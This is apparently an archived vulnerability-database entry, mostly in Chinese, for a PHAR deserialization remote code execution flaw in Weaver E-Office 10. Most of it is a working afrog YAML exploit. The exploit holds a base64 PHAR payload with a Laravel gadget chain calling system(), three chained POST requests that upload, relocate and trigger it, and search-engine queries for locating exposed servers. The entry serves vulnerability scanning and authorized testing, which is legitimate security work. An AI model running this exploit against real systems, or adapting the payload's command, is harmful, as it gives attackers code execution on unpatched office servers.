---
title: 'e-office10-atuh-file-phar-deserialization-rce: 泛微E-office 10 atuh-file存在phar反序列化漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微E-Office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-office10-atuh-file-phar-deserialization-rce.yaml
biupoc_url: https://poc.biu.life/ti/OlAvpOMFfF6XVN-67SpoZkDRq5Ion3ozHMMtYPuT35KrX56iVmwshkymigX4aCkRBjj1KwNW4zY8gJS43XH3UfLt1_pIsk95fZAI0Dh2LqpoyvZP0HgJ_CGLRAjhcyfDlsqsAjfG-r1Z1R1rRhDdp_fKaA
references:
- https://cn-sec.com/archives/2614556.html
- https://peiqif4ck.github.io/penetrationtest/2024/03/articles/b8f9d080e95e9930/
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Office10%E7%89%88%E6%9C%AC%E5%B0%8F%E4%BA%8Ev10.0_20240222%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_42353842/article/details/137151780
- https://zhuanlan.zhihu.com/p/691331028
- https://stack.chaitin.com/vuldb/detail/e9bf2da4-0146-42b8-96e2-ab182256284c
- https://www.hnitns.com/index.php?id=214
- https://y4tacker.github.io/2024/03/27/year/2024/3/%E6%B3%9B%E5%BE%AEE-Office10%E6%9C%80%E6%96%B0%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
- https://cn-sec.com/archives/2615098.html
- https://cn-sec.com/archives/2618771.html
---

# e-office10-atuh-file-phar-deserialization-rce: 泛微E-office 10 atuh-file存在phar反序列化漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OlAvpOMFfF6XVN-67SpoZkDRq5Ion3ozHMMtYPuT35KrX56iVmwshkymigX4aCkRBjj1KwNW4zY8gJS43XH3UfLt1_pIsk95fZAI0Dh2LqpoyvZP0HgJ_CGLRAjhcyfDlsqsAjfG-r1Z1R1rRhDdp_fKaA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微E-Office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微E-office 10 处理上传的PHAR文件时存在缺陷。攻击者能够上传伪装的PHAR文件到服务器，利用PHP处理PHAR文件时自动进行的反序列化机制来触发远程代码执行。hunter: web.body="eoffice10"&&web.body="eoffice_loading_tip"fofa: app="泛微-EOffice" && body="eoffice_loading_tip" && body="eoffice10"

## PoC

```yaml
id: e-office10-atuh-file-phar-deserialization-rce

info:
  name: 泛微E-office 10 atuh-file存在phar反序列化漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    泛微E-office 10 处理上传的PHAR文件时存在缺陷。攻击者能够上传伪装的PHAR文件到服务器，利用PHP处理PHAR文件时自动进行的反序列化机制来触发远程代码执行。 
    hunter: web.body="eoffice10"&&web.body="eoffice_loading_tip"
    fofa: app="泛微-EOffice" && body="eoffice_loading_tip" && body="eoffice10"
  reference:
    - https://mp.weixin.qq.com/s/RDyadHPXgGa4ABK4M1RMPQ
    - https://mp.weixin.qq.com/s/zFQ1DZZojm3ww1jq0ReVhw
  tags: e-office,phar,rce,deserialization
  created: 2024/12/17

set:
  boundary: randomLowercase(8)
  payload: base64Decode("R0lGODlhPD9waHAgX19IQUxUX0NPTVBJTEVSKCk7ID8+DQpEAQAAAQAAABEAAAABAAAAAAAOAQAATzo0MDoiSWxsdW1pbmF0ZVxCcm9hZGNhc3RpbmdcUGVuZGluZ0Jyb2FkY2FzdCI6Mjp7czo5OiIAKgBldmVudHMiO086MjU6IklsbHVtaW5hdGVcQnVzXERpc3BhdGNoZXIiOjE6e3M6MTY6IgAqAHF1ZXVlUmVzb2x2ZXIiO3M6Njoic3lzdGVtIjt9czo4OiIAKgBldmVudCI7TzozODoiSWxsdW1pbmF0ZVxCcm9hZGNhc3RpbmdcQnJvYWRjYXN0RXZlbnQiOjE6e3M6MTA6ImNvbm5lY3Rpb24iO3M6Mzc6ImVjaG8gOXlNODZFU3lGQlhORHdDaDZOYnN4eTl3cmNRclAyNVAiO319CAAAAHRlc3QudHh0BAAAAEvbA2YEAAAADH5/2KQBAAAAAAAAdGVzdIEpwGmDhmYzxumoAjJwcaz4EdU+AgAAAEdCTUI=")
rules:
  r0:
    request:
      method: POST
      path: /eoffice10/server/public/api/attachment/atuh-file
      headers:
        Content-Type: multipart/form-data; boundary={{boundary}}
      body: "--{{boundary}}\r\nContent-Disposition: form-data; name=\"Filedata\"; filename=\"register.inc\"\r\nContent-Type: image/jpeg\r\n\r\n{{payload}}\r\n--{{boundary}}--"
    expression: response.status == 200 && response.body.bcontains(b'"attachment_id":')
    output:
      search: '"\"attachment_id\":\"(?P<attachment_id>.+?)\",".bsubmatch(response.body)'
      attachment_id: search["attachment_id"]
  r1:
    request:
      method: POST
      path: /eoffice10/server/public/api/attachment/path/migrate
      body: source_path=&desc_path=phar%3A%2F%2F..%2F..%2F..%2F..%2Fattachment%2F
    expression: response.status == 200 && response.body.bcontains(b'"status":1')
  r2:
    request:
      method: POST
      path: /eoffice10/server/public/api/empower/import
      body: type=tttt&file={{attachment_id}}
    expression: response.status == 200 && response.body.bcontains(b'9yM86ESyFBXNDwCh6Nbsxy9wrcQrP25P') && response.body.bcontains(b'"code":"no_file"')
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_e-office10-atuh-file-phar-deserialization-rce-泛微e-office-10-atuh-file存在phar反序列化漏洞.yaml`](../../pocs/2025/2025_e-office10-atuh-file-phar-deserialization-rce-泛微e-office-10-atuh-file存在phar反序列化漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-office10-atuh-file-phar-deserialization-rce.yaml
- https://cn-sec.com/archives/2614556.html
- https://peiqif4ck.github.io/penetrationtest/2024/03/articles/b8f9d080e95e9930/
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Office10%E7%89%88%E6%9C%AC%E5%B0%8F%E4%BA%8Ev10.0_20240222%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_42353842/article/details/137151780
- https://zhuanlan.zhihu.com/p/691331028
- https://stack.chaitin.com/vuldb/detail/e9bf2da4-0146-42b8-96e2-ab182256284c
- https://www.hnitns.com/index.php?id=214
- https://y4tacker.github.io/2024/03/27/year/2024/3/%E6%B3%9B%E5%BE%AEE-Office10%E6%9C%80%E6%96%B0%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90/
- https://cn-sec.com/archives/2615098.html
- https://cn-sec.com/archives/2618771.html
